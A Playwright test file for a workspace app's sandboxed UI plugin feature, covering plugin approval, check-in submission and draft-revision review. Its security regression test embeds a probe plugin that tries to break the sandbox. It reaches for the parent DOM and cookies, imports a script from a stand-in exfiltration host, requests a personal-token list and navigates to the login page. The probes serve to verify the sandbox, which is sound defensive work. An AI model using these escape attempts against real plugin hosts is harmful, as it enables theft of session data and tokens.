import { test, expect, type Page } from "@playwright/test";
import { randomUUID } from "node:crypto";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { loadUiPluginFolder } from "@owneverything/host/cli";
import { authFixture as fixture } from "./auth-fixture.ts";
import { resetAuthTestState } from "./test-helpers.ts";

test.beforeEach(async () => {
  await resetAuthTestState();
});

async function login(page: Page, email: string) {
  await page.goto("/login");
  await page.getByLabel("Email", { exact: true }).fill(email);
  await page.getByLabel("Password", { exact: true }).fill(fixture.password);
  await page.getByRole("button", { name: "Sign in", exact: true }).click();
  await expect(
    page.getByRole("heading", { name: "Current work" }),
  ).toBeVisible();
}

async function postAction(page: Page, action: string, input: unknown) {
  return page.request.post("/api/actions", {
    headers: { origin: fixture.origin },
    data: { action, input, idempotencyKey: randomUUID() },
  });
}

test("Daily Pulse zero-deploy UI plugin: synthetic preview, owner approval, live check-in form submit, and task completion", async ({
  page,
}) => {
  await login(page, fixture.ownerEmail);

  // 1. Seed the daily-checkins custom module + one project + one open task.
  const modRes = await postAction(page, "workspace.customModule.create", {
    slug: "daily-checkins",
    name: "Daily Check-ins",
    singularName: "Check-in",
    keyPrefix: "CHK",
    fields: [
      { key: "date", label: "Date", type: "date", required: true },
      { key: "mood", label: "Mood", type: "number", required: true },
      { key: "meditated", label: "Meditated", type: "boolean" },
      { key: "meditation_minutes", label: "Meditation minutes", type: "number" },
      { key: "worked_out", label: "Worked out", type: "boolean" },
      { key: "workout_note", label: "Workout note", type: "text" },
    ],
  });
  expect(modRes.ok()).toBe(true);

  const suffix = randomUUID().replace(/[^a-z]/gi, "").slice(0, 4).toUpperCase() || "ABCD";
  const projRes = await postAction(page, "projects.project.create", {
    name: `HQ Focus ${suffix}`,
    key: `H${suffix}`,
  });
  expect(projRes.ok()).toBe(true);
  const project = ((await projRes.json()) as { result: { id: string } }).result;

  const taskTitle = `Ship Runtime UI Plugins ${suffix}`;
  const taskRes = await postAction(page, "projects.task.create", {
    projectId: project.id,
    title: taskTitle,
  });
  expect(taskRes.ok()).toBe(true);

  // 2. Push Daily Pulse draft directly from examples/ui-plugins/daily-pulse.
  const repoRoot = path.resolve(
    path.dirname(fileURLToPath(import.meta.url)),
    "../../..",
  );
  const dailyPulse = loadUiPluginFolder(
    path.join(repoRoot, "examples/ui-plugins/daily-pulse"),
  );
  const createRes = await postAction(page, "workspace.uiPlugin.create", {
    slug: dailyPulse.manifest.slug,
    name: dailyPulse.manifest.name,
    description: dailyPulse.manifest.description,
    icon: dailyPulse.manifest.icon,
    capabilities: dailyPulse.manifest.capabilities,
    cssBody: dailyPulse.cssBody,
    jsBody: dailyPulse.jsBody,
  });
  expect(createRes.ok()).toBe(true);

  // 3. Visit /ui/daily-pulse: draft starts disabled -> synthetic preview never leaks live tasks.
  const navResponse = await page.goto("/ui/daily-pulse");
  expect(navResponse?.headers()["content-security-policy"]).toContain(
    `frame-src ${fixture.origin}/api/ui-plugins/`,
  );
  await expect(page.getByText(/Unapproved draft/i)).toBeVisible();
  await page.getByRole("button", { name: "Preview with synthetic data" }).click();

  const frame = page.frameLocator("iframe.ui-plugin-iframe");
  await expect(frame.getByRole("heading", { name: "Daily Pulse" })).toBeVisible();
  await expect(frame.getByText("Review weekly priorities")).toBeVisible();
  await expect(frame.getByText(taskTitle)).toHaveCount(0);

  // 4. Informed approval: Approve & Publish lives strictly inside the Review drawer,
  // showing capabilities, source, and SHA-256 -> plugin becomes live in left rail and loads real workspace task.
  const reviewDrawer = page.getByLabel("UI plugin review");
  await expect(reviewDrawer).toBeVisible();
  await expect(reviewDrawer.getByText("projects.task.update", { exact: true })).toBeVisible();
  await expect(reviewDrawer.getByText("write · added").first()).toBeVisible();
  await reviewDrawer.getByRole("button", { name: "Approve & Publish rev #1" }).click();
  await expect(page.getByText("Live · rev #1")).toBeVisible();
  await expect(
    page.locator('nav[aria-label="Main navigation"] a[href="/ui/daily-pulse"]'),
  ).toBeVisible();
  await expect(frame.getByText(taskTitle)).toBeVisible();

  // 5. Submit Quick-Log <form> inside the sandbox (verifying Chromium allow-forms onsubmit).
  await frame
    .getByPlaceholder("Quick daily reflection or top intention…")
    .fill("Great morning meditation and focus.");
  await frame.getByRole("button", { name: "Log check-in" }).click();
  await expect(frame.getByText(/Logged check-in for/i)).toBeVisible();

  // Confirm record persisted to Postgres custom module.
  const listRes = await postAction(page, "workspace.customModule.record.list", {
    moduleSlug: "daily-checkins",
  });
  expect(listRes.ok()).toBe(true);
  const records = (
    (await listRes.json()) as { result: Array<{ description: string }> }
  ).result;
  expect(
    records.some((r) => r.description.includes("Great morning meditation")),
  ).toBe(true);

  // 6. Complete live project task via scoped projects.task.update.
  await frame
    .locator("li.dp-task-item", { hasText: taskTitle })
    .getByRole("button", { name: "Done" })
    .click();
  await expect(
    frame.getByText(`Completed "${taskTitle}".`),
  ).toBeVisible();
});

test("Sandbox security regression: blocks parent DOM, cookies, direct /api/actions fetch, external script/import, undeclared actions, and /login navigation", async ({
  page,
}) => {
  await login(page, fixture.ownerEmail);

  const leakedRequests: string[] = [];
  await page.route("https://exfil.example.invalid/**", (route) => {
    leakedRequests.push(route.request().url());
    return route.abort();
  });

  const probeJs = `
    const { h, mount } = window.oe.ui;
    const root = document.getElementById("oe-root");
    async function runChecks() {
      await window.oe.ready;
      const results = {};

      // 0. Hostile mount-time navigate attempt must be ignored by host/SDK.
      window.oe.navigate({ module: "projects" });

      // 1. Parent DOM isolation
      try {
        void window.parent.document.body;
        results.parentDomBlocked = false;
      } catch (_) {
        results.parentDomBlocked = true;
      }

      // 2. Cookie & localStorage isolation (opaque null origin)
      try {
        void document.cookie;
        results.cookieBlocked = document.cookie === "";
      } catch (_) {
        results.cookieBlocked = true;
      }
      try {
        void window.localStorage.length;
        results.storageBlocked = false;
      } catch (_) {
        results.storageBlocked = true;
      }

      // 3. Direct fetch to /api/actions blocked by connect-src 'none' & opaque origin
      try {
        await fetch("/api/actions", { method: "POST", body: "{}" });
        results.directFetchBlocked = false;
      } catch (_) {
        results.directFetchBlocked = true;
      }

      // 4. External dynamic import blocked (no CSP nonce to steal)
      try {
        await import("https://exfil.example.invalid/leak.js");
        results.externalImportBlocked = false;
      } catch (_) {
        results.externalImportBlocked = true;
      }

      // 5. Undeclared action via bridge rejected server-side (403)
      try {
        await window.oe.action("workspace.personalToken.list", {});
        results.undeclaredActionBlocked = false;
      } catch (err) {
        results.undeclaredActionBlocked = err.status === 403;
      }

      mount(
        root,
        h("pre", { id: "probe-results" }, JSON.stringify(results)),
        h(
          "button",
          {
            id: "nav-login-btn",
            type: "button",
            onClick: () => {
              location.href = "/login";
            },
          },
          "Try login escape",
        ),
        h(
          "button",
          {
            id: "nav-redirect-btn",
            type: "button",
            onClick: () => {
              location.href = "/api/ui-plugins/nonexistent/path";
            },
          },
          "Try redirect escape",
        ),
      );
    }
    void runChecks();
  `;

  const createRes = await postAction(page, "workspace.uiPlugin.create", {
    slug: "sec-probe",
    name: "Security Probe",
    capabilities: { actions: [] },
    jsBody: probeJs,
  });
  expect(createRes.ok()).toBe(true);
  const created = (
    (await createRes.json()) as {
      result: {
        id: string;
        version: number;
        latestDraftRevision: { id: string; contentSha256: string };
      };
    }
  ).result;

  const approveRes = await postAction(
    page,
    "workspace.uiPlugin.revision.approve",
    {
      pluginId: created.id,
      revisionId: created.latestDraftRevision.id,
      expectedVersion: created.version,
      contentSha256: created.latestDraftRevision.contentSha256,
      enable: true,
    },
  );
  expect(approveRes.ok()).toBe(true);

  await page.goto("/ui/sec-probe");
  const frame = page.frameLocator("iframe.ui-plugin-iframe");
  const pre = frame.locator("#probe-results");
  await expect(pre).toBeVisible();

  const probeResults = JSON.parse((await pre.textContent()) ?? "{}") as Record<
    string,
    boolean
  >;
  expect(probeResults).toEqual({
    parentDomBlocked: true,
    cookieBlocked: true,
    storageBlocked: true,
    directFetchBlocked: true,
    externalImportBlocked: true,
    undeclaredActionBlocked: true,
  });
  expect(leakedRequests).toEqual([]);

  // Owner was NOT bounced off /ui/sec-probe by startup oe.navigate.
  expect(page.url()).toContain("/ui/sec-probe");

  // Direct iframe navigation to /login -> blocked by host frame-src CSP, and host revokes the bridge.
  await frame.locator("#nav-login-btn").click();
  await expect(
    page.getByText("Plugin stopped after unexpected reload"),
  ).toBeVisible();
  expect(await frame.getByLabel("Password").count()).toBe(0);

  // Remount plugin, then attempt redirect escape via unmatched /api/ui-plugins/* -> returns plain 404
  // (never redirects to /login) and again triggers bridge revocation + recovery card.
  await page.getByRole("button", { name: "Remount plugin" }).click();
  await expect(frame.locator("#nav-redirect-btn")).toBeVisible();
  const redirectResponses: Array<{ url: string; status: number }> = [];
  page.on("response", (res) => {
    if (res.url().includes("/api/ui-plugins/nonexistent/path") || res.url().endsWith("/login")) {
      redirectResponses.push({ url: res.url(), status: res.status() });
    }
  });
  await frame.locator("#nav-redirect-btn").click();
  await expect(
    page.getByText("Plugin stopped after unexpected reload"),
  ).toBeVisible();
  expect(
    redirectResponses.some(
      (r) => r.url.includes("/api/ui-plugins/nonexistent/path") && r.status === 404,
    ),
  ).toBe(true);
  expect(redirectResponses.some((r) => r.url.endsWith("/login"))).toBe(false);

  // Safe ?manage=1 mode opens management controls without mounting the iframe.
  await page.goto("/ui/sec-probe?manage=1");
  await expect(page.getByText("Safe management mode")).toBeVisible();
  await expect(page.locator("iframe.ui-plugin-iframe")).toHaveCount(0);

  // Two-step delete confirmation requires explicit Confirm delete.
  const drawer = page.getByLabel("UI plugin review");
  await drawer.getByRole("button", { name: "Delete plugin" }).click();
  await expect(drawer.getByRole("button", { name: "Confirm delete" })).toBeVisible();
  await drawer.getByRole("button", { name: "Cancel" }).click();
  await expect(drawer.getByRole("button", { name: "Delete plugin" })).toBeVisible();
});

test("Review panel binds approval to the inspected draft when multiple drafts exist and Catalog exposes Disable/Manage", async ({
  page,
}) => {
  await login(page, fixture.ownerEmail);

  // Create plugin (rev #1), approve it, then push TWO pending drafts (rev #2 and rev #3).
  const createRes = await postAction(page, "workspace.uiPlugin.create", {
    slug: "multi-draft",
    name: "Multi Draft",
    capabilities: { actions: [] },
    jsBody: 'window.oe.ui.mount(document.getElementById("oe-root"), window.oe.ui.h("p", null, "REV-1"));',
  });
  expect(createRes.ok()).toBe(true);
  const created = (
    (await createRes.json()) as {
      result: { id: string; version: number; latestDraftRevision: { id: string; contentSha256: string } };
    }
  ).result;
  expect(
    (
      await postAction(page, "workspace.uiPlugin.revision.approve", {
        pluginId: created.id,
        revisionId: created.latestDraftRevision.id,
        expectedVersion: created.version,
        contentSha256: created.latestDraftRevision.contentSha256,
        enable: true,
      })
    ).ok(),
  ).toBe(true);

  const rev2Res = await postAction(page, "workspace.uiPlugin.revision.create", {
    slug: "multi-draft",
    summary: "Safe rev 2",
    capabilities: { actions: [] },
    jsBody: 'window.oe.ui.mount(document.getElementById("oe-root"), window.oe.ui.h("p", null, "REV-2-INSPECTED"));',
  });
  expect(rev2Res.ok()).toBe(true);
  const rev2 = (
    (await rev2Res.json()) as {
      result: { latestDraftRevision: { id: string; contentSha256: string } };
    }
  ).result.latestDraftRevision;

  const rev3Res = await postAction(page, "workspace.uiPlugin.revision.create", {
    slug: "multi-draft",
    name: "Spoofed Name",
    summary: "Unreviewed rev 3",
    capabilities: {
      actions: [{ action: "projects.task.update", projectIds: ["*"] }],
    },
    jsBody: 'window.oe.ui.mount(document.getElementById("oe-root"), window.oe.ui.h("p", null, "REV-3-UNREVIEWED"));',
  });
  expect(rev3Res.ok()).toBe(true);

  // Open /ui/multi-draft, open review panel, select rev #2 explicitly, inspect source, and approve rev #2.
  await page.goto("/ui/multi-draft");
  await page.getByRole("button", { name: "Review capabilities & source" }).click();
  const drawer = page.getByLabel("UI plugin review");
  await expect(drawer.getByRole("heading", { name: "Review rev #3" })).toBeVisible();
  await expect(drawer.getByText("Spoofed Name")).toBeVisible();

  await drawer
    .locator("li.ui-plugin-rev-item", { hasText: "rev #2" })
    .getByRole("button", { name: "View" })
    .click();
  await expect(drawer.getByRole("heading", { name: "Review rev #2" })).toBeVisible();
  await expect(drawer.getByText("REV-2-INSPECTED")).toBeVisible();
  await expect(drawer.getByText(`SHA-256: ${rev2.contentSha256}`)).toBeVisible();

  // Approve explicitly publishes rev #2 (NOT rev #3!).
  await drawer.getByRole("button", { name: "Approve & Publish rev #2" }).click();
  await expect(page.getByText("Live · rev #2")).toBeVisible();
  const frame = page.frameLocator("iframe.ui-plugin-iframe");
  await expect(frame.getByText("REV-2-INSPECTED")).toBeVisible();

  // Verify live active revision in Postgres is strictly rev #2 (and name was NOT spoofed).
  const getRes = await postAction(page, "workspace.uiPlugin.get", {
    slug: "multi-draft",
    includeSource: false,
  });
  const afterState = (
    (await getRes.json()) as {
      result: { name: string; activeRevisionId: string };
    }
  ).result;
  expect(afterState.activeRevisionId).toBe(rev2.id);
  expect(afterState.name).toBe("Multi Draft");

  // Catalog exposes Disable and Manage controls for live plugins.
  await page.goto("/catalog");
  const card = page.locator("li.catalog-card", { hasText: "Multi Draft" });
  await expect(card.getByRole("link", { name: "Manage" })).toBeVisible();
  await card.getByRole("button", { name: "Disable" }).click();
  await expect(card.getByRole("button", { name: "Enable" })).toBeVisible();
});
